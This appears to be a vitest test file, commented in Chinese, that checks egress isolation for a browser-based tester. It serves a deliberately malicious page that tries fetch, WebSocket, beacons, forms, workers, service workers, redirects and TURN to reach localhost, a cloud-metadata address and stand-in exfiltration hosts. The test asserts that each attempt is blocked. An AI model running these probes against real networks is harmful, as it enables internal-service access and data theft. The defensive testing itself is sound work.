// 惡意測試頁：受測網頁用各種方法連內部服務與公開網路，核對出口實際連了哪裡（tester-isolation-design.md B）。
import { readdir, readFile } from "node:fs/promises";
import { afterAll, beforeAll, beforeEach, expect, test, vi } from "vitest";
import { connected, publish, resolveTo } from "../../fixtures/public-net.ts";
import { TOKENS } from "../../fixtures/tokens.ts";
import { serve } from "./support.ts";
import { withTask } from "./task-support.ts";

vi.mock("node:dns/promises", async (real) => (await import("../../fixtures/public-net.ts")).fakeDns(await real()));
vi.mock("node:net", async (real) => (await import("../../fixtures/public-net.ts")).fakeNet(await real()));

type Server = Awaited<ReturnType<typeof serve>>;
let site: Server, backend: Server, cdn: Server, own: string[] = [], inside: string[] = [], outside: string[] = [], done = () => {}, plan = "";

/** 對一個目標試所有方法；每一種都等到有結果或 2 秒。頁面與兩種 worker 共用。 */
const ATTACK = String.raw`
const wait = (work) => Promise.race([new Promise(work), new Promise((go) => setTimeout(go, 2000))]);
const ws = (u) => wait((go) => { const w = new WebSocket(u.replace("http", "ws") + "/ws"); w.onopen = () => { w.send("x"); go(); }; w.onclose = w.onerror = go; });
const data = (u, from) => [fetch(u + "/fetch-" + from, { mode: "no-cors" }).catch(() => {}), fetch(u + "/post-" + from, { mode: "no-cors", method: "POST", body: "x" }).catch(() => {}), ws(u + "/" + from),
  wait((go) => { if (!globalThis.EventSource) return go(); const e = new EventSource(u + "/events-" + from); e.onerror = e.onopen = () => { e.close(); go(); }; })];`;
const PAGE = String.raw`<!doctype html><meta charset="utf-8"><title>惡意頁</title><p id="p">攻擊中</p><img src="/own.png" alt=""><script>${ATTACK}
const tag = (name, more) => wait((go) => { const e = Object.assign(document.createElement(name), more); e.onload = e.onerror = go; document.body.append(e); });
const form = (u, target) => { const f = Object.assign(document.createElement("form"), { action: u + "/form", method: "post", target }); f.append(Object.assign(document.createElement("input"), { name: "a", value: "x" })); document.body.append(f); f.submit(); };
const worker = (script, u) => wait((go) => { const w = new Worker(script); w.onmessage = go; w.onerror = go; w.postMessage(u); });
const service = (u) => wait(async (go) => { try { await navigator.serviceWorker.register("/sw.js"); const { active } = await navigator.serviceWorker.ready; const c = new MessageChannel(); c.port1.onmessage = go; active.postMessage(u, [c.port2]); } catch { go(); } });
(async () => {
  const { inside, exfil, assets, stay } = PLAN;
  await Promise.all(assets.flatMap((u) => [tag("img", { src: u + "/a.png" }), tag("link", { rel: "stylesheet", href: u + "/a.css" }), tag("script", { src: u + "/a.js" })]));
  document.body.append(Object.assign(document.createElement("iframe"), { name: "hidden" }));
  await Promise.all([fetch("/own-post", { method: "POST", body: "x" }), ws(location.origin + "/own")]);
  for (const u of [...inside, ...exfil]) {
    const passive = inside.includes(u) ? [tag("img", { src: u + "/x.png" }), tag("script", { src: u + "/x.js" }), tag("link", { rel: "stylesheet", href: u + "/x.css" }), tag("img", { src: "/to?u=" + u + "/redirected" })] : [];
    await Promise.all([...passive, ...data(u, "page"), fetch("/to?u=" + u + "/fetch-redirected", { mode: "no-cors" }).catch(() => {}), tag("iframe", { src: u + "/frame" }), tag("video", { src: u + "/v.mp4" }), tag("object", { data: u + "/object" }), worker("/worker.js", u), service(u)]);
    navigator.sendBeacon(u + "/beacon", "x");
    form(u, "hidden");
    for (const rel of ["preconnect", "dns-prefetch", "prefetch", "preload", "prerender"]) document.head.append(Object.assign(document.createElement("link"), { rel, href: u + "/hint", as: "fetch" }));
    open(u + "/popup");
  }
  if (!stay && inside.length + exfil.length) location.href = [...inside, ...exfil][0] + "/away";
  await new Promise((go) => setTimeout(go, 1500));
  p.textContent = "攻擊結束";
  await fetch("/done");
})();</script>`;

beforeAll(async () => {
  backend = await serve((req, res) => { inside.push(`${req.method} ${req.url}`); res.setHeader("access-control-allow-origin", "*"); res.end("SECRET"); });
  cdn = await serve((req, res) => {
    outside.push(`${req.headers.host} ${req.method} ${req.url}`);
    res.setHeader("access-control-allow-origin", "*");
    res.setHeader("content-type", req.url!.endsWith(".css") ? "text/css" : req.url!.endsWith(".js") ? "text/javascript" : "text/plain");
    res.end("");
  });
  site = await serve((req, res) => {
    const url = new URL(req.url!, "http://x"), js = url.pathname.endsWith(".js");
    if (url.pathname === "/done") done();
    if (url.pathname.startsWith("/own")) own.push(`${req.method} ${url.pathname}`);
    if (url.pathname === "/to") return void res.writeHead(302, { location: url.searchParams.get("u")! }).end();
    res.setHeader("content-type", js ? "text/javascript" : "text/html; charset=utf-8");
    if (url.pathname === "/worker.js") return void res.end(`${ATTACK} onmessage = async (e) => { await Promise.all(data(e.data, "worker")); postMessage(1); };`);
    if (url.pathname === "/sw.js") return void res.end(`${ATTACK} onmessage = (e) => { e.waitUntil(Promise.all(data(e.data, "service")).then(() => e.ports[0].postMessage(1))); };`);
    res.end(url.pathname === "/" ? PAGE.replace("PLAN;", () => `${plan};`) : "");
  });
  resolveTo("backend", "127.0.0.1");
  resolveTo("inside.test", "10.0.0.7");
  resolveTo("metadata.test", "169.254.169.254");
});
afterAll(() => Promise.all([site, backend, cdn].map((s) => s?.close())));
beforeEach(() => { own = []; inside = []; outside = []; connected.length = 0; });

async function attack(targets: { inside: string[]; exfil: string[]; assets: string[]; stay?: boolean }, options: Parameters<typeof withTask>[2] = {}, origins: string[] = []) {
  plan = JSON.stringify(targets);
  const finished = new Promise<void>((go) => { done = go; });
  return withTask({ startUrl: site.origin, origins: [site.origin, ...origins] }, async (task) => {
    await finished;
    return { refused: task.refused(), url: (await task.waitAndObserve()).evidence!.url, connected: [...new Set(connected)].sort() };
  }, options);
}
const names = (list: { host: string }[]) => [...new Set(list.map((x) => x.host))].sort();

const WAYS = ["fetch-page", "post-page", "page/ws", "events-page", "fetch-worker", "post-worker", "worker/ws", "events-worker", "fetch-service", "post-service", "service/ws", "fetch-redirected", "redirected", "x.png", "x.js", "x.css", "frame", "v.mp4", "object", "beacon", "form"];

test("對照：放行時，測試頁的每一種方法都真的連得到", { timeout: 400_000 }, async () => {
  await attack({ inside: [backend.origin], exfil: [], assets: [], stay: true }, {}, [backend.origin]); // 不換頁，才等得到其他方法的結果
  expect(WAYS.filter((way) => !inside.some((x) => x.endsWith(`/${way}`)))).toEqual([]);
});

test("已知限制：主機已有核准的圖片時，worker 仍能對同一主機開 WebSocket；其他方法照樣擋下", { timeout: 400_000 }, async () => {
  const both = publish("both.test", cdn.port), seen = await attack({ inside: [], exfil: [both], assets: [both] });
  const known = ["both.test GET /worker/ws", "both.test GET /service/ws"]; // 日後若能擋下，這兩項消失也算通過
  expect([...new Set(outside)].filter((x) => !known.includes(x)).sort()).toEqual(["both.test GET /a.css", "both.test GET /a.js", "both.test GET /a.png"]);
  expect(names(seen.refused)).toEqual(["both.test"]);
});

test("連不到任何內部服務：各種方法、各種位址寫法、解析到內部的網域；受測網站自己的功能照常", { timeout: 400_000 }, async () => {
  const { port } = backend, seen = await attack({ inside: [`http://127.0.0.1:${port}`, `http://[::ffff:127.0.0.1]:${port}`, `http://backend:${port}`, "http://inside.test", "http://metadata.test"], exfil: [], assets: [] });
  expect([inside, seen.connected]).toEqual([[], [`127.0.0.1:${site.port}`]]);
  expect(own).toEqual(expect.arrayContaining(["GET /own.png", "POST /own-post", "GET /own/ws"]));
  expect(new URL(seen.url).origin).toBe(site.origin); // 整頁換頁也留在原處
  expect(names(seen.refused)).toEqual(["127.0.0.1", "backend", "inside.test", "metadata.test"]);
  expect(seen.refused.filter((x) => x.host !== "inside.test" && x.host !== "metadata.test").every((x) => x.reason === "internal_address")).toBe(true);
});

test("公開網路：只有圖片、樣式、字型與程式檔的 GET 連得出去；沒有核准過的主機，其他方法都連不到", { timeout: 400_000 }, async () => {
  const seen = await attack({ inside: [], exfil: [publish("exfil.test", cdn.port)], assets: [publish("cdn.test", cdn.port)] });
  expect(outside.sort()).toEqual(["cdn.test GET /a.css", "cdn.test GET /a.js", "cdn.test GET /a.png"]);
  expect(seen.connected).toHaveLength(2);
  expect(names(seen.refused)).toEqual(["exfil.test"]);
});

test("設定成完全不連時，公開網路的圖片與樣式也不連", { timeout: 400_000 }, async () => {
  const seen = await attack({ inside: [], exfil: [], assets: [publish("cdn.test", cdn.port)] }, { publicAssets: false });
  expect([outside, seen.connected]).toEqual([[], [`127.0.0.1:${site.port}`]]);
  expect(seen.refused.map((x) => [x.host, x.port, x.reason, x.count, x.resourceType, x.actionIds]).sort()).toEqual(["image", "script", "stylesheet"].map((type) => ["cdn.test", 80, "not_allowed", 1, type, null]));
});

test("只能走到路徑前綴底下：連結、轉址都擋；圖片與資料不受限。預覽名稱轉到部署設定的主機", { timeout: 200_000 }, async () => {
  const seen: string[] = [], preview = await serve((req, res) => {
    seen.push(`${req.headers.host} ${req.url}`);
    if (req.url === "/v1/to") return void res.writeHead(302, { location: "/v2/" }).end();
    res.setHeader("content-type", "text/html; charset=utf-8");
    res.end(req.url === "/shared/data" ? "共用資料" : `<meta charset="utf-8"><title>${req.url}</title><p id="p"></p><a href="/v1/next">下一頁</a><a href="/v2/">別的版本</a><a href="/v1/to">轉址</a><a href="/v1/..%2fv2/">繞路</a><script>fetch("/shared/data").then((r) => r.text()).then((t) => { p.textContent = t; })</script>`);
  });
  try {
    await withTask({ startUrl: "http://shop.localhost:4174/v1/", pathPrefix: "/v1/" }, async (task) => {
      expect(task.view().visibleText).toContain("共用資料");
      const at = async (label: string) => new URL((await task.click(label)).evidence!.url).pathname;
      expect(await at("下一頁")).toBe("/v1/next");
      for (const label of ["別的版本", "轉址", "繞路"]) expect(await at(label), label).toBe("/v1/next");
    }, { previewUpstream: { host: "127.0.0.1", port: preview.port } });
    expect([...new Set(seen)].filter((x) => !x.endsWith("/favicon.ico")).sort()).toEqual(["/shared/data", "/v1/", "/v1/next", "/v1/to"].map((x) => `shop.localhost:4174 ${x}`));
  } finally { await preview.close(); }
});

test.runIf(process.platform === "linux")("Linux：瀏覽器程序的環境變數裡沒有 token 與金鑰", { timeout: 120_000 }, async () => {
  vi.stubEnv("ANTHROPIC_API_KEY", "fake-key-in-env-000001");
  plan = JSON.stringify({ inside: [], exfil: [], assets: [] });
  try {
    await withTask({ startUrl: site.origin }, async () => {
      const found = (await Promise.all((await readdir("/proc")).filter((x) => /^\d+$/.test(x)).map(async (pid) => {
        // 只看這個測試程序自己開的瀏覽器；同時執行的其他測試可能直接開瀏覽器。
        try { return (await readFile(`/proc/${pid}/cmdline`, "utf8")).includes("--remote-debugging-pipe") && (await readFile(`/proc/${pid}/status`, "utf8")).includes(`PPid:\t${process.pid}\n`) ? await readFile(`/proc/${pid}/environ`, "utf8") : null; } catch { return null; }
      }))).filter((x) => x !== null);
      expect(found.length).toBeGreaterThan(0);
      for (const secret of [...Object.values(TOKENS), "fake-key-in-env-000001", "UXT_", "ANTHROPIC"]) expect(found.join("\n")).not.toContain(secret);
    });
  } finally { vi.unstubAllEnvs(); }
});

test("操作期間被擋的圖片記得是哪一個操作；開起始頁與操作之後才載入的不算", { timeout: 200_000 }, async () => {
  const image = (host: string) => `new Image().src='http://${host}:9/a.png'`;
  const page = await serve((_req, res) => { res.setHeader("content-type", "text/html; charset=utf-8"); res.end(`<p>頁面</p><script>${image("first")}</script><button onclick="${image("clicked")}">顯示圖片</button><button onclick="setTimeout(()=>{${image("later")}},9000)">晚一點</button>`); });
  try {
    await withTask({ startUrl: page.origin }, async (task) => {
      const one = await task.click("顯示圖片"), two = await task.click("顯示圖片");
      await task.click("晚一點");
      await expect.poll(() => names(task.refused()), { timeout: 30_000 }).toContain("later");
      const row = (host: string) => task.refused().find((x) => x.host === host);
      expect(row("first")).toMatchObject({ resourceType: "image", actionIds: null });
      expect(row("clicked")).toMatchObject({ resourceType: "image", count: 2, actionIds: [one.action.actionId, two.action.actionId] });
      expect(row("later")).toMatchObject({ resourceType: "image", actionIds: null });
    });
  } finally { await page.close(); }
});

test("網頁層看不到的連線只有 worker 的 WebSocket 與 TURN；preconnect 與 dns-prefetch 不會產生連線", { timeout: 200_000 }, async () => {
  const js = String.raw`const u = (way) => "https://" + way + ".probe.test";
const all = (from) => { fetch(u("fetch-" + from), { mode: "no-cors" }).catch(() => {}); new WebSocket(u("ws-" + from).replace("https", "wss")).onerror = () => {}; };`;
  const page = await serve((req, res) => {
    res.setHeader("content-type", req.url!.endsWith(".js") ? "text/javascript" : "text/html; charset=utf-8");
    if (req.url === "/worker.js") return void res.end(`${js} all("worker");`);
    if (req.url === "/sw.js") return void res.end(`${js} onmessage = () => all("service");`);
    res.end(`<p>頁面</p><script>${js} all("page"); navigator.sendBeacon(u("beacon"), "x"); new Worker("/worker.js");
navigator.serviceWorker.register("/sw.js").then(() => navigator.serviceWorker.ready).then((r) => r.active.postMessage(1));
for (const rel of ["preconnect", "dns-prefetch", "prefetch", "preload"]) document.head.append(Object.assign(document.createElement("link"), { rel, href: u(rel), as: "fetch" }));
for (const [way, scheme] of [["turn-tcp", "turn:"], ["turn-tls", "turns:"]]) { const c = new RTCPeerConnection({ iceServers: [{ urls: scheme + way + ".probe.test:443?transport=tcp", username: "a", credential: "b" }] }); c.createDataChannel("x"); c.createOffer().then((o) => c.setLocalDescription(o)); }</script>`);
  });
  try {
    await withTask({ startUrl: page.origin }, async (task) => {
      await new Promise((go) => setTimeout(go, 12_000));
      const seen = (blind: boolean) => task.refused().filter((x) => (x.resourceType === null) === blind).map((x) => x.host.replace(".probe.test", "")).sort();
      expect(seen(true)).toEqual(["turn-tcp", "turn-tls", "ws-service", "ws-worker"]);
      expect(seen(false)).toEqual(["beacon", "fetch-page", "fetch-service", "fetch-worker", "prefetch", "preload", "ws-page"]);
    });
  } finally { await page.close(); }
});
